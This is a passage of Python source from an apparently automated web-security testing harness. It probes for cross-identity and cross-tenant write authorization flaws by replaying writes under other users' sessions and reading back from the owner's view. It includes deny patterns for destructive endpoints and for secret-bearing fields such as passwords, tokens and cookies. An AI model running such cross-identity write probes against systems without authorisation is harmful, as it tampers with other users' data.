        return req_fn(method, url, identity=actor_id, **kw)
    except TypeError:
        return req_fn(method, url, **kw)

def _load_l0_ownership_index(rundir):
    if not rundir or not isinstance(rundir, str):
        return ownership.OwnershipIndex()
    try:
        rd = os.path.abspath(rundir)
    except Exception:                                             # noqa: BLE001
        rd = str(rundir)
    path, rg_path = os.path.join(rd, "l0_ids.json"), os.path.join(rd, state.FILES["resource_graph"])

    def _sig(p):
        try:
            st = os.stat(p)
            return (int(st.st_mtime_ns), int(st.st_size))
        except OSError:
            return None

    sig = (_sig(path), _sig(rg_path))
    with _L0_OWNERSHIP_CACHE_LOCK:
        if (cached := _L0_OWNERSHIP_CACHE.get(rd)) is not None and cached[0] == sig:
            return cached[1]
    idx = ownership.OwnershipIndex()
    if sig[0] is not None:
        try:
            with open(path, encoding="utf-8") as fh:
                idx = ownership.build_ownership_index_from_l0_ids(json.load(fh))
        except Exception:                                         # noqa: BLE001
            idx = ownership.OwnershipIndex()
    if sig[1] is not None:
        try:
            with open(rg_path, encoding="utf-8") as fh:
                rg_payload = json.load(fh)
            if isinstance(rg_payload, dict) and isinstance(bindings := rg_payload.get("live_bindings"), list):
                obs_by_col: dict[str, list[dict]] = {}
                for b in bindings:
                    if isinstance(b, dict) and b.get("created_by_test") is True and (oid := str(b.get("object_id") or "").strip()) and (owner := str(b.get("owner_identity") or "").strip()):
                        ep_u = str(b.get("endpoint") or "").strip()
                        col_path = contracts.url_path(ep_u) if ep_u else f"/{str(b.get('resource') or '').strip()}"
                        if col_path and col_path != "/":
                            obs_by_col.setdefault(col_path, []).append({"id": oid, "owner": owner, "ref": str(b.get("source_ref") or "resource_graph.json")})
                if obs_by_col:
                    extra_idx = ownership.build_ownership_index_from_records([{"collection_url": col, "collection_scope": col, "resource_type": "object", "records": recs} for col, recs in obs_by_col.items()])
                    idx = ownership.OwnershipIndex({**dict(idx), **dict(extra_idx)}, {**dict(getattr(idx, "by_scoped_id", {}) or {}), **dict(getattr(extra_idx, "by_scoped_id", {}) or {})})
        except Exception:                                         # noqa: BLE001
            pass
    with _L0_OWNERSHIP_CACHE_LOCK:
        _L0_OWNERSHIP_CACHE[rd] = (sig, idx)
    return idx

def write_authz_replay_enabled() -> bool:
    return os.environ.get("FX_WRITE_AUTHZ_REPLAY", "1").strip() != "0"

def _ownership_index_for_runtime(runtime):
    if not ownership.scoped_ownership_enabled():
        return ownership.OwnershipIndex()
    rt = runtime if isinstance(runtime, dict) else {}
    return rt["ownership_index"] if isinstance(rt.get("ownership_index"), dict) else (_load_l0_ownership_index(rt.get("rundir")) if rt.get("rundir") else ownership.OwnershipIndex())

def _owner_matches_actor(owner_val, actor_id):
    ov, aid = str(owner_val or "").strip().lower(), str(actor_id or "").strip().lower()
    return bool(ov and aid and (ov == aid or any(ov.endswith(sep + aid) for sep in (":", "/", "@"))))

def _identity_matches_owner(owner_val, iid, ident_rec):
    if _owner_matches_actor(owner_val, iid):
        return True
    if not isinstance(ident_rec, dict) or not (owner := str(owner_val or "").strip().lower()):
        return False
    aliases = set()
    claim_keys = ("sub", "user", "username", "email", "id", "uid", "user_id", "account", "identity_id", "name")
    sess = ident_rec.get("session")
    for obj, keys in ((ident_rec, ("identity_id", "username", "name", "email", "account", "user")), (ident_rec.get("claims"), claim_keys), (ident_rec.get("echo"), claim_keys), (sess.get("claims_echo") if isinstance(sess, dict) else None, claim_keys)):
        if isinstance(obj, dict):
            aliases.update(str(v).strip().lower() for k in keys if isinstance(v := obj.get(k), (str, int)) and not isinstance(v, bool) and str(v).strip())
    return owner in aliases or any(_owner_matches_actor(owner, alias) for alias in aliases)

def _find_identity_for_owner(owner_val, auth_ctx, origin):
    if not owner_val or not isinstance(auth_ctx, dict):
        return None
    for item in auth_ctx.get("identities") or ():
        if isinstance(item, dict) and (iid := str(item.get("identity_id") or "").strip()) and iid != "anonymous":
            item_origin = contracts.url_origin(str(item.get("origin") or auth_ctx.get("origin") or ""))
            if (not origin or not item_origin or item_origin == origin) and _identity_matches_owner(owner_val, iid, item):
                return iid
    return None

def _lookup_nonpublic_owner(ownership_index, endpoint, auth_ctx, ep_origin):
    entry = ownership.lookup_ownership_for_url(ownership_index, endpoint) if isinstance(ownership_index, dict) else None
    for obs in (entry.get("observations") or ()) if isinstance(entry, dict) else ():
        if isinstance(obs, dict) and obs.get("public") is not True and obs.get("owner"):
            ov = str(obs["owner"]).strip()
            return ov, (_find_identity_for_owner(ov, auth_ctx, ep_origin) or ""), str(obs.get("team") or "").strip().lower()
    return "", "", ""

def _scoped_entries_for_scope(ownership_index, scope):
    scoped = ownership._scoped_map_of(ownership_index) if isinstance(ownership_index, dict) else {}
    if not (target_scope := ownership._norm_path(scope)):
        return []
    out = []
    for key, entry in scoped.items():
        if isinstance(key, (tuple, list)) and len(key) == 2 and isinstance(entry, dict) and ownership._norm_path(key[0]) == target_scope and (k_oid := ownership._clean_str(key[1])):
            owner, team, public = "", "", False
            for obs in entry.get("observations") or ():
                if isinstance(obs, dict):
                    owner = owner or (str(obs["owner"]).strip() if obs.get("owner") else "")
                    team = team or (str(obs["team"]).strip() if obs.get("team") else "")
                    public = public or (obs.get("public") is True)
            out.append({"oid": k_oid, "owner": owner, "team": team, "public": public})
    return out

def _cross_identity_candidate_urls(endpoint_url, ownership_index=None, *, current_actor="", limit=6):
    if not isinstance(endpoint_url, str) or not endpoint_url:
        return []
    try:
        sp = urllib.parse.urlsplit(tools.normalize_url(endpoint_url))
    except Exception:                                             # noqa: BLE001
        return []
    origin = contracts.url_origin(endpoint_url)
    if not (segs := ([s for s in (sp.path or "/").split("/") if s] if origin else [])):
        return []
    out, seen, max_n = [], {urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path or "/", sp.query, ""))}, max(1, min(12, int(limit or 6)))

    def _add(idx, new_seg):
        if len(out) < max_n:
            cand = urllib.parse.urlunsplit((sp.scheme, sp.netloc, "/" + "/".join([*segs[:idx], new_seg, *segs[idx + 1:]]), sp.query, ""))
            if contracts.url_origin(cand) == origin and cand not in seen and not contracts.has_ambiguous_url_syntax(cand):
                seen.add(cand)
                out.append(cand)

    def _pref(scope, current_id=""):
        rows = [r for r in _scoped_entries_for_scope(ownership_index, scope) if r["oid"] != current_id]
        if rows and current_actor:
            rows.sort(key=lambda r: (0 if (r.get("owner") and not _owner_matches_actor(r["owner"], current_actor)) else (1 if not r.get("owner") else 2), 0 if (r.get("owner") and r.get("team")) else 1))
        return rows

    for idx, seg in enumerate(segs):
        if contracts.is_template_segment(seg):
            for row in _pref("/" + "/".join(segs[:idx]) if idx > 0 else "/")[:max_n]:
                _add(idx, row["oid"])
            if len(out) >= max_n:
                return out
    for idx, seg in enumerate(segs):
        try:
            dec = urllib.parse.unquote(seg)
        except Exception:                                         # noqa: BLE001
            dec = seg
        if contracts.looks_like_object_id(dec):
            for row in _pref("/" + "/".join(segs[:idx]) if idx > 0 else "/", current_id=dec)[:max_n]:
                _add(idx, row["oid"])
            if len(out) >= max_n:
                break
    return out

def _write_readback_candidates(task, endpoint, runtime, ownership_index=None):
    ep = tools.normalize_url(endpoint or "")
    ep_origin = contracts.url_origin(ep)
    if not ep or not ep_origin:
        return []
    out, seen = [], set()

    def _add(raw_u):
        if isinstance(raw_u, str) and raw_u.strip():
            try:
                nu = tools.normalize_url(raw_u.strip().split("#", 1)[0])
            except Exception:                                     # noqa: BLE001
                return
            if nu and contracts.url_origin(nu) == ep_origin and not contracts.has_placeholders(nu) and not contracts.has_ambiguous_url_syntax(nu) and nu not in seen:
                seen.add(nu)
                out.append(nu)

    for u in contracts.resolve_explicit_readback_urls(task, ep)[0]:
        _add(u)
    try:
        ep_sp = urllib.parse.urlsplit(ep)
    except ValueError:
        ep_sp = None
    if ep_sp is not None:
        raw_segs = [s for s in (ep_sp.path or "/").split("/") if s]
        if id_positions := contracts.id_positions(ep_sp.path or "/"):
            last_id = id_positions[-1]
            if (detail_path := "/" + "/".join(raw_segs[:last_id + 1])) != "/":
                _add(urllib.parse.urlunsplit((ep_sp.scheme, ep_sp.netloc, detail_path, "", "")))
            if last_id > 0:
                _add(urllib.parse.urlunsplit((ep_sp.scheme, ep_sp.netloc, "/" + "/".join(raw_segs[:last_id]), "", "")))
        _add(urllib.parse.urlunsplit((ep_sp.scheme, ep_sp.netloc, ep_sp.path or "/", "", "")))
        if inferred := _infer_readback_url(task, ep):
            _add(inferred)
        try:
            for u in discover_readback_candidates(task, ep, runtime=runtime):
                _add(u)
                if len(out) >= 8:
                    break
        except Exception:                                         # noqa: BLE001
            pass
    return out[:8]

_WRITE_REPLAY_FORBIDDEN_PATH_RE = re.compile(r"(?:^|/)(?:delete|remove|revoke|logout|signout|destroy|drop|purge|truncate|deactivate|disable|reset|restore|shutdown|reboot|approve|reject|settle|release|pay|transfer|refund|withdraw)(?:/|$)", re.I)
_WRITE_PROBE_UNSAFE_FIELD_RE = re.compile(r"(?:pass(?:wd|word)?|pwd|secret|token|csrf|xsrf|nonce|auth|jwt|session|cookie|api[_-]?key|private[_-]?key|role|is_admin|admin|privilege|permission|owner|tenant|team)", re.I)

def _write_replay_is_destructive(method, endpoint):
    if str(method or "").upper() == "DELETE":
        return True
    try:
        path = urllib.parse.unquote(contracts.url_path(endpoint))
    except Exception:                                             # noqa: BLE001
        path = str(endpoint or "")
    return bool(_DESTRUCTIVE_ACTION_PATH_RE.search(path) or _WRITE_REPLAY_FORBIDDEN_PATH_RE.search(path))

def _norm_write_boundary_url(url):
    try:
        sp = urllib.parse.urlsplit(tools.normalize_url(str(url or "")))
        return urllib.parse.urlunsplit((sp.scheme.lower(), sp.netloc.lower(), sp.path or "/", urllib.parse.urlencode(sorted(urllib.parse.parse_qsl(sp.query, keep_blank_values=True)), doseq=True), ""))
    except Exception:                                             # noqa: BLE001
        return ""

def _find_l0_write_identity_boundary(rundir, method, endpoint):
    if not rundir or not isinstance(rundir, str) or not os.path.isdir(logs_dir := os.path.join(rundir, "logs")):
        return None
    target_method, target_url = str(method or "").upper(), _norm_write_boundary_url(endpoint)
    if not target_method or not target_url:
        return None
    allowed, denied = {}, {}
    try:
        names = [fn for fn in sorted(os.listdir(logs_dir)) if fn.startswith("l0-") and fn.endswith(".jsonl")]
    except OSError:
        return None
    for fn in names:
        p = os.path.join(logs_dir, fn)
        try:
            with open(p, encoding="utf-8", errors="replace") as fh:
                for lineno, raw in enumerate(fh, 1):
                    if not raw.strip() or target_method not in raw or not isinstance(rec := _safe_json_loads(raw), dict):
                        continue
                    if rec.get("event") != "tool_call" or rec.get("tool") not in (None, "http_request"):
                        continue
                    args = _safe_json_loads(rec.get("args")) if isinstance(rec.get("args"), str) else rec.get("args")
                    args = args if isinstance(args, dict) else {}
                    if str(rec.get("method") or args.get("method") or "GET").upper() != target_method or _norm_write_boundary_url(rec.get("url") or args.get("url") or "") != target_url:
                        continue
                    rh = _safe_json_loads(rec.get("result_head")) if isinstance(rec.get("result_head"), str) else rec.get("result_head")
                    rh = rh if isinstance(rh, dict) else {}
                    st = rh.get("status") if (isinstance(rh.get("status"), int) and not isinstance(rh.get("status"), bool)) else rec.get("status")
                    if not isinstance(st, int) or isinstance(st, bool) or st not in (200, 201, 202, 204, 401, 403):
                        continue
                    ident = str(rec.get("observed_by") or rec.get("identity_used") or rh.get("identity_used") or rec.get("identity") or "anonymous").strip() or "anonymous"
                    body = next((b for b in (rh.get("body"), rh.get("body_head"), rec.get("evidence_body")) if isinstance(b, str) and b), "")
                    info = {"identity": ident, "status": st, "body": body[:8192], "content_type": str(rh.get("content_type") or rec.get("content_type") or "").strip(), "evidence_ref": state.normalize_evidence_ref(rundir, p, lineno), "line": lineno, "log_path": p}
                    if 200 <= st < 300:
                        if ident not in allowed or (allowed[ident]["status"] != 200 and st == 200):
                            allowed[ident] = info
                    elif ident not in denied or denied[ident]["status"] not in (401, 403):
                        denied[ident] = info
        except OSError:
            continue
    cands = [((1 if ai["status"] == 200 else 0, 1 if ai.get("body") else 0), aid, ai, did, di) for aid, ai in allowed.items() for did, di in denied.items() if aid != did]
    if not cands:
        return None
    _, a_id, a_info, d_id, d_info = max(cands, key=lambda x: x[0])
    wp = {"mode": "observed_boundary", "allowed_identity": a_id, "allowed_status": a_info["status"], "denied_identity": d_id, "denied_status": d_info["status"], "allowed_evidence_ref": a_info["evidence_ref"], "denied_evidence_ref": d_info["evidence_ref"]}
    return {"function": "observed_boundary", **wp, "allowed_body": a_info["body"], "allowed_content_type": a_info["content_type"], "denied_body": d_info["body"], "method": target_method, "url": endpoint, "write_probe": dict(wp)}

def _hydrate_origin_sessions(sessions, auth_ctx, ep_origin):
    if ep_origin and isinstance(auth_ctx, dict) and not any(k != "anonymous" for k in sessions):
        for iid, item, hdrs_m, cookies_m in _iter_materialised_origin_identities(auth_ctx, ep_origin, check_sess_origin=False):
            if hdrs_m or cookies_m:
                sessions[iid] = {"origin": ep_origin, "headers": hdrs_m, "cookies": cookies_m, "pin_session": False, "login": item.get("login") or {}}
    return sessions

def _select_write_replay_actors(task, runtime, *, endpoint, ownership_index):
    ep_origin = contracts.url_origin(endpoint)
    auth_ctx = runtime.get("auth_context") if isinstance(runtime.get("auth_context"), dict) else {}
    task_auth = runtime.get("task_auth") if isinstance(runtime.get("task_auth"), dict) else {}
    sessions = _hydrate_origin_sessions(dict(task_auth.get("sessions")) if isinstance(task_auth.get("sessions"), dict) else {}, auth_ctx, ep_origin)
    if not (non_anon := [k for k in sessions if k != "anonymous"]):
        return {"error": "write_identity_unavailable", "sessions": sessions}
    if not (clean := [iid for iid in non_anon if not _actor_dict(iid, runtime, origin=ep_origin).get("conflicts")]):
        return {"error": "write_identity_claims_conflict", "sessions": sessions}
    owner_val, owner_id_str, owner_team = _lookup_nonpublic_owner(ownership_index, endpoint, auth_ctx, ep_origin)
    owner_id = owner_id_str or None
    prov = task.get("l0_provenance") if isinstance(task.get("l0_provenance"), dict) else {}
    obs_by, obs_team = str(prov.get("observed_by") or "").strip(), str(prov.get("source_identity_team") or "").strip().lower()
    raw_fixed = task.get("identity_id")
    fixed = raw_fixed.strip() if isinstance(raw_fixed, str) and raw_fixed.strip() else (str(task_auth.get("identity_id") or "").strip() if task.get("pin_session") and str(task_auth.get("identity_id") or "").strip() != "anonymous" else "")
    try:
        import slot_asserts as _sa
        admin_roles = set(_sa._ADMIN_ROLES)
    except Exception:                                             # noqa: BLE001
        admin_roles = {"admin", "superadmin", "root", "administrator"}
    if fixed:
        if fixed not in sessions:
            return {"error": "fixed_identity_unavailable", "sessions": sessions}
        if fixed not in clean:
            return {"error": "write_identity_claims_conflict", "sessions": sessions}
        picked_id = fixed
    else:
        low = [iid for iid in clean if str(_actor_dict(iid, runtime, origin=ep_origin).get("role") or "").strip().lower() not in admin_roles] or clean
        candidates = [iid for iid in low if iid != owner_id] or [iid for iid in clean if iid != owner_id] or low
        target_team = owner_team or obs_team
        cross = [iid for iid in candidates if target_team and (tm := str(_actor_dict(iid, runtime, origin=ep_origin).get("team") or "").strip().lower()) and tm != target_team]
        picked_id = (([iid for iid in cross if iid != obs_by] or cross) or [iid for iid in candidates if iid != obs_by] or candidates)[0]
    reader_id = owner_id if (owner_id and owner_id in sessions) else next((c for c in (obs_by, str(task_auth.get("identity_id") or "").strip()) if c and c in sessions and c not in ("anonymous", picked_id)), next((iid for iid in clean if iid != picked_id), None))
    if not reader_id:
        return {"error": "write_owner_readback_identity_unavailable", "picked_id": picked_id, "sessions": sessions}
    return {"picked_id": picked_id, "reader_id": reader_id, "owner_value": owner_val, "owner_identity": owner_id, "reference_identity": obs_by if obs_by in sessions else "", "sessions": sessions, "origin": ep_origin}

def _write_readback_value_from_before(field_name, ptype, before_pages, marker):
    pt = str(ptype or "").strip().lower()
    before_val = next((obj.get(field_name) for page in (before_pages or {}).values() if isinstance(obj := _safe_json_loads(page.get("body") or ""), dict) and field_name in obj), None)
    if pt == "integer":
        return (before_val + 1) if (isinstance(before_val, int) and not isinstance(before_val, bool)) else 1
    if pt == "number":
        return (before_val + 1) if (isinstance(before_val, (int, float)) and not isinstance(before_val, bool)) else 1
    if pt == "boolean":
        return (not before_val) if isinstance(before_val, bool) else True
    if pt == "array":
        return (list(before_val) if isinstance(before_val, list) else []) + [marker]
    if pt == "object":
        return {**(dict(before_val) if isinstance(before_val, dict) else {}), "note": marker}
    return marker

def _write_probe_payload(task, target_field, target_value, *, json_mode=True):
    return _write_payload_with_siblings(task, target_field, target_value, json_mode=json_mode, include_file_placeholders=False)

def _write_contract_json_mode(task):
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    ct = str(rc.get("content_type") or "").lower()
    return True if "json" in ct else (False if (ct and ("form" in ct or "multipart" in ct)) else bool(rc.get("json_like") is True and not (rc.get("form_page") or task.get("form_page"))))

def _resolve_replay_kind(attack: str) -> str:
    atk = str(attack or "").strip().lower()
    return atk if (atk in ("idor", "unauth_access", "func_authz", "auth_bypass", "jwt_alg_none", "stale_session") or evidence_assert.is_implemented(atk)) else evidence_assert.infer_kind({"title": atk})

def _run_write_authz_replay(task, attempts, runtime, *, attempts_out=None):
    attack, kind = str(task.get("attack") or "").strip().lower(), _resolve_replay_kind(task.get("attack"))
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, iso_fn, audit_fn = runtime["request_fn"], runtime["isolated_request_fn"], runtime["audit_fn"]
    mk_att, attach_att = runtime["harness_attempt_fn"], runtime["attach_audit_fn"]
    task_auth = runtime.get("task_auth") if isinstance(runtime.get("task_auth"), dict) else None
    ownership_index = _ownership_index_for_runtime(runtime)
    allow_state_probe = resolve_state_probe_allowed(runtime.get("allow_state_probe"))
    if not endpoint or method not in contracts.WRITE_METHODS:
        return None

    def _record_skip(code, why, *, actor_id="anonymous", source="write_authz_probe_skipped"):
        att = mk_att(task, method, endpoint, None, None, "", False, why, source=source, identity_used=actor_id)
        if isinstance(att, dict):
            att.update(assert_error=str(code), assert_tier=None, assert_terminal=False, assert_passed=False, assert_supported=False, assert_state="not_evaluated", assert_reason=str(why), evidence_ref="", evidence_refs=[], write_probe={"mode": "skipped", "reason_code": str(code), "reason": str(why)})
        _append_attempt(att, attempts_out)
        return None

    def _plain_att(status_code, body_text, actor_id, reason, *, req_body=None, ref="", refs=None, method_used=None, url_used=None, source="write_authz_probe", tier=evidence_assert.TIER_EXPLAINED, extra=None, log_path="", audit_line=0):
        m_u, u_u = str(method_used or method).upper(), str(url_used or endpoint)
        att = mk_att(task, m_u, u_u, req_body, status_code, body_text or "", False, reason, source=source, identity_used=actor_id)
        if isinstance(att, dict):
            att.update(assert_tier=tier, assert_supported=(tier != evidence_assert.TIER_UNIMPLEMENTED), assert_passed=False, assert_terminal=True, assert_reason=reason, identity_used=actor_id, **(extra if isinstance(extra, dict) else {}))
            if clean_refs := [r for r in (refs or ([ref] if ref else [])) if isinstance(r, str) and r.strip()]:
                attach_att(att, ev_ref=clean_refs[0], ev_refs=clean_refs, log_path=log_path, audit_line=audit_line)
            else:
                att["evidence_ref"], att["evidence_refs"] = "", []
        _append_attempt(att, attempts_out)
        return None

    def _finish_verdict(verdict, *, actor_id, method_used, url_used, req_body, body_text, status_for_att, refs, ref_log_path="", ref_audit_line=0, source="write_authz_probe", extra_fields=None, finding_endpoint=None):
        passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
        att = mk_att(task, method_used, url_used, req_body, status_for_att, body_text or "", bool(passed and supported), reason, source=source, identity_used=actor_id)
        if isinstance(att, dict):
            att["identity_used"] = actor_id
            att.update(_verdict_attempt_fields(verdict), **(extra_fields if isinstance(extra_fields, dict) else {}))
            attach_att(att, ev_ref=(refs[0] if refs else ""), ev_refs=list(refs or []), log_path=ref_log_path, audit_line=ref_audit_line)
        f_ep = finding_endpoint or url_used
        if passed and supported:
            return _commit_confirmed_finding(task, [att], attempts_out, attack=attack, endpoint=f_ep, method=method_used, title=f"{attack}：{f_ep}（{reason[:80]}）", model_evidence=body_text or "", request={"method": method_used, "url": url_used, "body": req_body}, response_short=body_text or "", evidence_ref=(refs[0] if refs else ""), evidence_refs=list(refs or []), source=source, reason=reason, verdict=verdict, extra_fields=extra_fields)
        if verdict.get("tier") == evidence_assert.TIER_T2 and _emit_t2_enabled() and bool(task.get("task_id")):
            fnd = _t2_finding_for(task, verdict, attack=attack, endpoint=f_ep, method=method_used, reason=reason, evidence_ref=(refs[0] if refs else ""), evidence_refs=list(refs or []), body=body_text or "", request_body=req_body, source=source)
            if not _is_valid_finding(fnd):
                if isinstance(att, dict):
                    att.update(assert_error="invalid_t2_finding", assert_tier=None, assert_state="not_evaluated")
                    _append_attempt(att, attempts_out)
                return None
            if isinstance(extra_fields, dict):
                for ek in ("write_probe", "snapshots"):
                    if isinstance(extra_fields.get(ek), dict):
                        fnd[ek] = dict(extra_fields[ek])
                        if ek == "write_probe" and isinstance(att, dict):
                            att[ek] = dict(extra_fields[ek])
            if isinstance(att, dict):
                _project_assert_fields(att, fnd)
            _append_attempt(att, attempts_out)
            return fnd
        _append_attempt(att, attempts_out)
        return None

    if not allow_state_probe:
        if isinstance(observed := _find_l0_write_identity_boundary(rundir, method, endpoint), dict):
            allowed_id, allowed_st, body_txt = str(observed.get("allowed_identity") or "anonymous"), observed.get("allowed_status"), observed.get("allowed_body") or ""
            headers = {"Content-Type": observed.get("allowed_content_type") or "application/json"}
            wp_meta = dict(observed.get("write_probe") or {})
            ctx = _build_ctx(
                task, actor_id=allowed_id, req_method=method, req_url=endpoint, resp=types.SimpleNamespace(status_code=allowed_st, text=body_txt, headers=headers, identity_used=allowed_id), runtime=runtime,
                baseline={"actor": observed.get("denied_identity") or "anonymous", "url": endpoint, "method": method, "status": observed.get("denied_status"), "headers": {}, "body": observed.get("denied_body") or ""},
                contrast={"actor": allowed_id, "url": endpoint, "method": method, "status": allowed_st, "headers": _lower_headers(headers), "body": body_txt},
                extra={"ownership": ownership_index, "write_probe": wp_meta},
            )
            verdict = _pin_task_resource(evidence_assert.assess_evidence(kind, body_txt, json.dumps({"method": method, "url": endpoint}), allowed_st, "", context=ctx, proposition={"principal": allowed_id, "action": method, "resource": endpoint}), endpoint)
            refs = [r for r in dict.fromkeys((observed.get("allowed_evidence_ref"), observed.get("denied_evidence_ref"))) if isinstance(r, str) and r]
            if verdict.get("tier") in (evidence_assert.TIER_T2, evidence_assert.TIER_T3):
                return _finish_verdict(verdict, actor_id=allowed_id, method_used=method, url_used=endpoint, req_body=None, body_text=body_txt, status_for_att=allowed_st, refs=refs, source="harness:multi_actor_replay:observed_write_boundary", extra_fields={"write_probe": wp_meta})
            return _plain_att(allowed_st, body_txt, allowed_id, str(verdict.get("reason") or "已消费 L0 观测边界但未形成越权结论"), ref=(refs[0] if refs else ""), refs=refs, source="harness:multi_actor_replay:observed_write_boundary", tier=(verdict.get("tier") if verdict.get("tier") in evidence_assert.VERDICT_TIERS else evidence_assert.TIER_T1), extra={"write_probe": wp_meta})
        if _write_replay_is_destructive(method, endpoint):
            return _record_skip("write_probe_destructive_endpoint_skipped", "默认黑盒档拒绝对破坏性写方法/动作端点（DELETE 或 delete/revoke/logout 等）发送任何写预检")
        rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
        declared_body = contracts.sanitize_param_names(rc.get("body_params") or ()) or contracts.sanitize_param_names(task.get("focus_params") or ())
        if not declared_body and attack == "unauth_access" and method in ("PUT", "PATCH") and isinstance(task, dict):
            return run_multi_actor_replay(dict(task, method="GET", discovered_method=method), attempts, runtime, attempts_out=attempts_out)
        if method not in ("POST", "PUT", "PATCH") or not declared_body:
            return _record_skip("write_probe_disabled", "未授权 --allow-state-probe 且端点不满足零副作用空校验预检条件，禁止发送写请求")
        actors = _select_write_replay_actors(task, runtime, endpoint=endpoint, ownership_index=ownership_index)
        if actors.get("error") and attack != "unauth_access":
            return _record_skip(str(actors.get("error") or "write_identity_unavailable"), "缺少可用于跨身份空校验预检的同源会话，拒绝发送写请求")
        actor_id, sessions = ("anonymous" if actors.get("error") else actors["picked_id"]), (actors.get("sessions") or {})
        rc_ct = str(rc.get("content_type") or "").strip()
        pre_headers = {"Content-Type": rc_ct.split(";")[0].strip()} if rc_ct else None
        try:
            with _switched_identity(task_auth, sessions, actor_id):
                w_resp = _call_as_actor(req_fn, actor_id, sessions, method, endpoint, data=b"", headers=pre_headers, timeout=10, allow_redirects=False) if actor_id != "anonymous" else iso_fn(method, endpoint, data=b"", headers=pre_headers, timeout=10, allow_redirects=False)
        except Exception as exc:                                  # noqa: BLE001
            return _record_skip("write_preflight_request_error", f"零副作用空校验预检请求异常：{type(exc).__name__}", actor_id=actor_id)
        w_st, w_body = getattr(w_resp, "status_code", None), getattr(w_resp, "text", None) or ""
        used_id = actual.strip() if (isinstance(actual := getattr(w_resp, "identity_used", None), str) and actual.strip()) else actor_id
        try:
            p_ref, p_ln, p_lp = audit_fn(rundir, method=method, url=endpoint, request_body="", status=w_st, body=w_body[:600], identity=used_id, source="write_empty_preflight", extra={"phase": "empty_validation_preflight", "mode": "blackbox_no_side_effect"})
        except Exception:                                         # noqa: BLE001
            p_ref, p_ln, p_lp = "", 0, ""
        wp_meta = {"mode": "empty_validation_preflight", "actor": used_id, "method": method, "target_url": endpoint, "status": w_st, "empty_body": True}
        if isinstance(w_st, int) and 200 <= w_st < 300:
            ctx = _build_ctx(task, actor_id=used_id, req_method=method, req_url=endpoint, req_body="", resp=types.SimpleNamespace(status_code=w_st, text=w_body, headers=_lower_headers(getattr(w_resp, "headers", None)), identity_used=used_id), runtime=runtime, extra={"ownership": ownership_index, "write_probe": wp_meta})
            verdict = _pin_task_resource(evidence_assert.assess_evidence(kind, w_body, json.dumps({"method": method, "url": endpoint, "body": ""}), w_st, "", context=ctx, proposition={"principal": used_id, "action": method, "resource": endpoint}), endpoint)
            if verdict.get("tier") in (evidence_assert.TIER_T2, evidence_assert.TIER_T3):
                return _finish_verdict(verdict, actor_id=used_id, method_used=method, url_used=endpoint, req_body="", body_text=w_body, status_for_att=w_st, refs=([p_ref] if p_ref else []), ref_log_path=p_lp, ref_audit_line=p_ln, source="harness:multi_actor_replay:empty_write_preflight", extra_fields={"write_probe": wp_meta})
        return _plain_att(w_st, w_body, used_id, f"默认黑盒无副作用档仅执行空校验预检（HTTP {w_st}），未确认跨身份持久化写入", ref=p_ref, refs=([p_ref] if p_ref else []), method_used=method, url_used=endpoint, source="harness:multi_actor_replay:empty_write_preflight", tier=evidence_assert.TIER_EXPLAINED, extra={"write_probe": wp_meta}, log_path=p_lp, audit_line=p_ln)

    if _write_replay_is_destructive(method, endpoint):
        return _record_skip("write_probe_destructive_endpoint_skipped", "拒绝对破坏性写方法/动作端点（DELETE 或 delete/revoke/logout 等）执行跨租户写重放")
    actors = _select_write_replay_actors(task, runtime, endpoint=endpoint, ownership_index=ownership_index)
    if actors.get("error"):
        return _record_skip(str(actors.get("error") or "write_identity_unavailable"), "跨租户写重放缺少可用同源主体或属主读回身份，零写请求退出", actor_id=str(actors.get("picked_id") or "anonymous"))
    picked_id, reader_id, sessions = actors["picked_id"], actors["reader_id"], actors.get("sessions") or {}
    target_url = endpoint
    if contracts.has_placeholders(endpoint):
        if not (cands := _cross_identity_candidate_urls(endpoint, ownership_index, current_actor=picked_id, limit=4)):
            return _record_skip("write_candidate_url_unavailable", "模板端点未能从 L0 归属表生成真实跨身份候选 URL，零写请求退出", actor_id=picked_id)
        target_url = cands[0]

    def _read_owner_page(rb_u: str, phase: str):
        try:
            resp_rb = _call_as_actor(req_fn, reader_id, sessions, "GET", rb_u, timeout=10, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            return None
        st_rb, body_rb, act_rb = getattr(resp_rb, "status_code", None), getattr(resp_rb, "text", None) or "", getattr(resp_rb, "identity_used", None) or reader_id
        try:
            ref_rb, ln_rb, lp_rb = audit_fn(rundir, method="GET", url=rb_u, status=st_rb, body=body_rb[:600], identity=act_rb, source="write_authz_probe", extra={"phase": phase, "target_method": method, "target_url": target_url})
        except Exception:                                         # noqa: BLE001
            ref_rb, ln_rb, lp_rb = "", 0, ""
        return {"url": rb_u, "status": st_rb, "body": body_rb, "ref": ref_rb, "content_type": _lower_headers(getattr(resp_rb, "headers", None)).get("content-type", ""), "log_path": lp_rb, "audit_line": ln_rb, "identity": act_rb} if (isinstance(st_rb, int) and 200 <= st_rb < 300 and body_rb.strip()) else None

    with _switched_identity(task_auth, sessions):
        pre_pages = {}
        for rb_u in _write_readback_candidates(task, target_url, runtime, ownership_index)[:4]:
            if (page := _read_owner_page(rb_u, "owner_readback_before")) is not None:
                pre_pages[rb_u] = page
                break
        if not pre_pages:
            return _record_skip("write_owner_readback_baseline_unavailable", "属主读回未取得可用 2xx 基线快照，拒绝向目标发送写请求", actor_id=reader_id)
        rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
        body_params = contracts.sanitize_param_names(rc.get("body_params") or ()) or contracts.sanitize_param_names(list((rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}).keys())) or contracts.sanitize_param_names(list(task.get("focus_params") or ()) + list(task.get("need_params") or ()))
        safe_fields = [f for f in body_params if not _WRITE_PROBE_UNSAFE_FIELD_RE.search(f)]
        if body_params and not safe_fields:
            return _record_skip("write_probe_no_safe_field", "写接口仅暴露认证/特权/租户敏感字段，拒绝自动写入避免越界副作用", actor_id=picked_id)
        target_field, marker = (safe_fields[0] if safe_fields else ""), f"parallax_probe_{uuid.uuid4().hex[:12]}"
        param_types = rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {}
        expect_marker = ""
        if target_field:
            target_val = _write_readback_value_from_before(target_field, param_types.get(target_field), pre_pages, marker)
